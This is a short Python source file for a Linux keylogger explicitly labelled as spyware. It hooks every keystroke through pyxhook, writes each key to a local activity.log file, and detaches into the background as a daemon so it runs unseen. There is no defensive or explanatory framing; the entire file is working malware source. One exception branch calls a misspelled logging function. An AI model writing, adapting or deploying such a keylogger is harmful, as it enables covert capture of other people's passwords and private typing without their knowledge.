import daemon
import logging
import pyxhook

class Keylogger:
	def __init__(self,name):
		self._name = name

	@property
	def name(self):
		return self._name
	@name.setter
	def name(self,new_name):
		self._name = new_name

	def start_logging(self):
		hook_manager = pyxhook.HookManager()
		hook_manager.KeyDown = self._keydown_callback
		hook_manager.HookKeyboard()
		hook_manager.start()

	def _keydown_callback(self,key):
		try:
			logging.debug(chr(key.Ascii))
		except:
			logging.dubug(f"Special Key:{key.Key}")



if __name__ ==  '__main__':
	logging.basicConfig(
		level=logging.DEBUG,
		filename='activity.log',
		format='Key : %(message)s',
	)

	logfile_handler= logging.getLogger().handlers[0].stream

	with daemon.DaemonContext(files_preserve=[logfile_handler]):
		keylogger = Keylogger('Key_logger_spyware')
		keylogger.start_logging()
